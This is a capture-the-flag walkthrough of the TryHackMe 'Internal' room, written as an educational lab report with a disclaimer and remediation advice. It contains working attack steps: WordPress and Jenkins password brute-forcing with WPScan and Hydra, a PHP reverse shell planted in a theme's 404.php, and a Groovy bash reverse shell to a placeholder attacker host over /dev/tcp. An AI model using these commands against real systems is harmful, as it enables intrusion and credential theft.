# Internal — TryHackMe Walkthrough

A walkthrough of the **Internal** room on TryHackMe, covering network reconnaissance, virtual-host configuration, WordPress enumeration, password discovery through WPScan, and authenticated remote code execution through the WordPress theme editor. The attack chain continues with a reverse shell as the web-server account, recovery of the `aubreanna` credentials from a file under `/opt`, SSH access, and discovery of an internal Jenkins service. SSH local port forwarding exposes Jenkins on the attacking machine, where credential testing and the Script Console are used to obtain another shell. Finally, a note in `/opt` provides the root credentials for SSH access.

> **Disclaimer:** This write-up is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, credentials, hashes, callback addresses, and flags are lab-specific. Do not publish recovered passwords or reuse them elsewhere.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Internal |
| Difficulty | Hard |
| Operating System | Linux — Ubuntu (the report shows Ubuntu 18.04.4 LTS after SSH access) |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), HTTP (80) |
| Web Application | WordPress 5.4.2 |
| Internal Service | Jenkins on `172.17.0.2:8080` |
| Main Weaknesses | WordPress credential exposure/weak password, theme editor code execution, exposed internal Jenkins service, weak Jenkins credentials, sensitive root credentials in `/opt` |
| Initial Access | WordPress administrator access → theme editor PHP reverse shell |
| First Shell | Web-server account (`www-data`) |
| User Access | `aubreanna` |
| Further Access | Jenkins Script Console → `jenkins` shell |
| Final Access | Root via credentials discovered in `/opt` |

## Scope

The assessment covers the externally reachable SSH and HTTP services, the `internal.thm` virtual host, WordPress enumeration and authentication, PHP execution through the WordPress theme editor, local credential discovery, SSH access, and access to the internal Docker-network Jenkins service through SSH tunnelling. The final stages cover Jenkins authentication, Groovy Script Console execution, and recovery of root credentials from a local note file.

## Objectives

- Enumerate exposed services and identify the web application.
- Add the target virtual host to the local `/etc/hosts` file.
- Enumerate the WordPress installation and identify its version and users.
- Test the WordPress administrator login using the discovered username.
- Obtain WordPress administrator access in the lab.
- Modify a theme's 404 template to execute a PHP reverse shell.
- Establish a shell and inspect local files for credentials.
- Recover the `aubreanna` credentials from `/opt`.
- SSH to the target and retrieve `user.txt`.
- Read `jenkins.txt` and identify the internal Jenkins endpoint.
- Create an SSH local port forward to `172.17.0.2:8080`.
- Test Jenkins credentials and access the Script Console.
- Execute a Groovy reverse shell and inspect `/opt` for root credentials.
- SSH as root and retrieve `root.txt`.

## Skills & Tools

`Nmap` · `Gobuster` · `WPScan` · `WordPress` · `Hydra` · `PHP` · `Pentestmonkey PHP Reverse Shell` · `Netcat` · `SSH` · `SSH Local Port Forwarding` · `Jenkins` · `Groovy` · `Linux Enumeration`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Configure internal.thm in /etc/hosts
        |
        v
Gobuster / WordPress discovery
        |
        v
WPScan: WordPress 5.4.2 and admin user
        |
        v
WPScan password attack
        |
        v
WordPress administrator login
        |
        v
Edit Twenty Seventeen 404.php
        |
        v
PHP reverse shell as www-data
        |
        v
Find aubreanna credentials under /opt
        |
        v
SSH as aubreanna
        |
        v
Read user.txt and jenkins.txt
        |
        v
SSH tunnel to 172.17.0.2:8080
        |
        v
Jenkins login password attack
        |
        v
Jenkins Script Console
        |
        v
Groovy reverse shell as jenkins
        |
        v
Find root credentials in /opt/note.txt
        |
        v
SSH as root and read root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Run a full TCP port scan with service and default-script detection. The report identifies SSH on port `22` and HTTP on port `80`.

```bash
nmap -sC -sV -p- <TARGET_IP>
```

![Internal walkthrough evidence 01](assets/internal-stage-01.png)

### 2. Configure the Virtual Host

The web application is intended to be accessed through the hostname `internal.thm`. Add the target IP and hostname to the attacking machine's `/etc/hosts` file.

```bash
sudo nano /etc/hosts
```

Add an entry using the current target address:

```text
<TARGET_IP> internal.thm
```

Save the file, then verify name resolution:

```bash
getent hosts internal.thm
```

![Internal walkthrough evidence 02](assets/internal-stage-02.png)

### 3. Web Enumeration and WordPress Discovery

Enumerate the virtual host for directories and files. The report identifies the WordPress blog under `/blog/`.

```bash
gobuster dir -u http://internal.thm/ -w <WORDLIST_PATH>
```

![Internal walkthrough evidence 03](assets/internal-stage-03.png)

Browse to the WordPress login page:

```text
http://internal.thm/blog/wp-login.php
```

The report identifies the WordPress installation as **version 5.4.2**.

![Internal walkthrough evidence 04](assets/internal-stage-04.png)

### 4. WordPress Enumeration with WPScan

Use WPScan to enumerate the WordPress installation, including users and relevant configuration details.

```bash
wpscan --url http://internal.thm/blog -e u
```

The report's WPScan output identifies the administrator username `admin` and also reports WordPress version and theme information.

![Internal walkthrough evidence 05](assets/internal-stage-05.png)

![Internal walkthrough evidence 06](assets/internal-stage-06.png)

### 5. Brute-Force the WordPress Login

With the administrator username identified, the report uses WPScan's password-attack feature against the WordPress login page.

```bash
wpscan --url http://internal.thm/blog --usernames admin --passwords <WORDLIST_PATH>
```

The original report records a successful password discovery for the `admin` account. The password is intentionally not repeated here; keep credentials out of a public repository.

![Internal walkthrough evidence 07](assets/internal-stage-07.png)

![Internal walkthrough evidence 08](assets/internal-stage-08.png)

![Internal walkthrough evidence 09](assets/internal-stage-09.png)

### 6. WordPress Theme Editor — Prepare the Reverse Shell

Log in to WordPress with the recovered lab administrator credentials. Navigate to **Appearance → Theme File Editor**, select the active **Twenty Seventeen** theme, and open its `404.php` template.

The report uses the PHP reverse-shell payload from Pentestmonkey. Configure the callback IP and port to match the attacking machine's reachable TryHackMe VPN interface and listener.

Reference: [Pentestmonkey PHP Reverse Shell](https://github.com/pentestmonkey/php-reverse-shell).

![Internal walkthrough evidence 10](assets/internal-stage-10.png)

In the reverse-shell PHP file, update the callback settings:

```php
$ip = '<ATTACKER_IP>';
$port = 1234;
```

The values above are placeholders; use the same port on the listener and in the PHP payload.

![Internal walkthrough evidence 11](assets/internal-stage-11.png)

The report shows the edited `404.php` template containing the reverse-shell code.

![Internal walkthrough evidence 12](assets/internal-stage-12.png)

### 7. Start the Listener and Trigger the PHP Shell

Start a Netcat listener on the attacking machine:

```bash
nc -nvlp 1234
```

Then request the modified WordPress theme file:

```text
http://internal.thm/blog/wp-content/themes/twentyseventeen/404.php
```

![Internal walkthrough evidence 13](assets/internal-stage-13.png)

When the PHP file executes, the listener should receive a connection. Verify the shell identity:

```bash
whoami
id
```

The report shows a shell running in the web-server context.

![Internal walkthrough evidence 14](assets/internal-stage-14.png)

### 8. Recover the `aubreanna` Credentials

The report inspects the `/opt` directory and finds a file named `wp-save.txt` containing a note and credentials for the `aubreanna` account.

```bash
cd /opt
ls -la
cat wp-save.txt
```

Treat the recovered password as sensitive lab evidence and do not include it in the public README.

![Internal walkthrough evidence 15](assets/internal-stage-15.png)

### 9. SSH Access as `aubreanna`

Use the recovered credentials to connect to the target over SSH:

```bash
ssh aubreanna@<TARGET_IP>
```

![Internal walkthrough evidence 16](assets/internal-stage-16.png)

After logging in, list the home directory and retrieve the user flag:

```bash
ls -la
cat user.txt
```

The report also identifies `jenkins.txt`, which describes the internal Jenkins service.

![Internal walkthrough evidence 17](assets/internal-stage-17.png)

Read the Jenkins note:

```bash
cat jenkins.txt
```

The note identifies Jenkins running at `172.17.0.2:8080`, which is reachable from the target's internal network.

![Internal walkthrough evidence 18](assets/internal-stage-18.png)

### 10. SSH Local Port Forwarding to Jenkins

Create a local SSH tunnel from the attacking machine to the Jenkins service inside the target's network:

```bash
ssh -L 8080:172.17.0.2:8080 aubreanna@<TARGET_IP>
```

Keep this SSH session open. On the attacking machine, open the forwarded Jenkins service:

```text
http://127.0.0.1:8080/
```

![Internal walkthrough evidence 19](assets/internal-stage-19.png)

The report confirms that the Jenkins login page is now accessible through the local forwarded port.

![Internal walkthrough evidence 20](assets/internal-stage-20.png)

### 11. Brute-Force the Jenkins Login

The report uses Hydra against the Jenkins form at the forwarded local endpoint. The request path and invalid-login response string must match the form observed in the lab.

```bash
hydra -s 8080 127.0.0.1 http-form-post "/j_acegi_security_check:j_username=^USER^&j_password=^PASS^:Invalid username or password" -L <USERNAME_WORDLIST> -P <PASSWORD_WORDLIST> -t 10 -w 30
```

Only perform password testing against the authorized lab instance. The original report records a successful Jenkins credential discovery; the password is omitted from this public write-up.

![Internal walkthrough evidence 21](assets/internal-stage-21.png)

### 12. Jenkins Script Console — Groovy Reverse Shell

After authenticating to Jenkins, navigate to **Manage Jenkins → Script Console**. The Script Console can execute Groovy code on the Jenkins host, so access to it effectively provides command execution in the Jenkins service context.

![Internal walkthrough evidence 22](assets/internal-stage-22.png)

Start a second Netcat listener on the attacking machine:

```bash
nc -nvlp 4444
```

![Internal walkthrough evidence 23](assets/internal-stage-23.png)

The report uses a Groovy script to launch a Bash reverse shell. Replace the callback address with the attacking machine's reachable VPN IP and keep the port aligned with the listener.

```groovy
def r = Runtime.getRuntime()
def p = r.exec(["/bin/bash", "-c",
  "exec 5<>/dev/tcp/<ATTACKER_IP>/4444; cat <&5 | while read line; do $line 2>&5 >&5; done"
] as String[])
p.waitFor()
```

Paste the adjusted script into the Jenkins Script Console and execute it. The listener should receive a connection.

![Internal walkthrough evidence 24](assets/internal-stage-24.png)

Verify the shell context:

```bash
whoami
id
```

The report shows the callback shell running as the `jenkins` service account.

### 13. Recover Root Credentials from `/opt`

The report inspects `/opt` from the Jenkins shell and discovers `note.txt`, which contains root credentials and indicates that the credentials are intended for SSH access.

```bash
cd /opt
ls -la
cat note.txt
```

Do not publish the root password in the repository.

![Internal walkthrough evidence 25](assets/internal-stage-25.png)

### 14. SSH as Root and Retrieve the Root Flag

Use the recovered root credentials to authenticate over SSH:

```bash
ssh root@<TARGET_IP>
```

Verify the account and read the root flag:

```bash
whoami
cat /root/root.txt
```

The final screenshot shows the root SSH session and the root flag.

![Internal walkthrough evidence 26](assets/internal-stage-26.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Weak WordPress administrator password | High | Enables administrator access and modification of application code |
| WordPress theme editor available to compromised administrator | Critical | Allows PHP execution in the web-server context |
| Sensitive credentials stored in `/opt/wp-save.txt` | High | Exposes SSH credentials for another user |
| Jenkins service reachable from the internal network | Medium | Adds an administrative attack surface not exposed directly to the external network |
| Weak Jenkins credentials | High | Enables access to the Script Console and command execution |
| Jenkins Script Console accessible to compromised account | Critical | Allows arbitrary Groovy execution in the Jenkins service context |
| Root credentials stored in `/opt/note.txt` | Critical | Exposes direct root SSH access |

## Remediation Recommendations

- Enforce strong, unique passwords and multi-factor authentication for WordPress and Jenkins.
- Disable password-based authentication where practical and protect login endpoints with rate limiting and monitoring.
- Keep WordPress core, themes, plugins, Jenkins, and all dependencies updated.
- Restrict access to the WordPress Theme File Editor; disable it in production where not required.
- Prevent web administrators from modifying executable PHP templates unless explicitly needed.
- Store secrets in a dedicated secret manager rather than plaintext files under `/opt` or application directories.
- Rotate credentials exposed during an assessment and avoid reusing passwords between services or operating-system accounts.
- Restrict Jenkins network access and bind administrative interfaces only to required interfaces.
- Limit Jenkins Script Console access to trusted administrators and audit all script execution.
- Avoid storing root credentials in plaintext; use SSH keys and controlled privilege delegation.
- Monitor changes to WordPress theme files, Jenkins administrative actions, and sensitive files under `/opt`.

## References

- [TryHackMe — Internal](https://tryhackme.com/room/internal)
- [WordPress — Hardening WordPress](https://wordpress.org/documentation/article/hardening-wordpress/)
- [WPScan](https://wpscan.com/)
- [Pentestmonkey PHP Reverse Shell](https://github.com/pentestmonkey/php-reverse-shell)
- [Jenkins — Script Console](https://www.jenkins.io/doc/book/managing/script-console/)
- [Hydra](https://github.com/vanhauser-thc/thc-hydra)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)

---

*All 26 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and placed beside the matching walkthrough stages from the original DOCX. Commands are copyable; target and callback addresses use placeholders, and recovered passwords are omitted.*
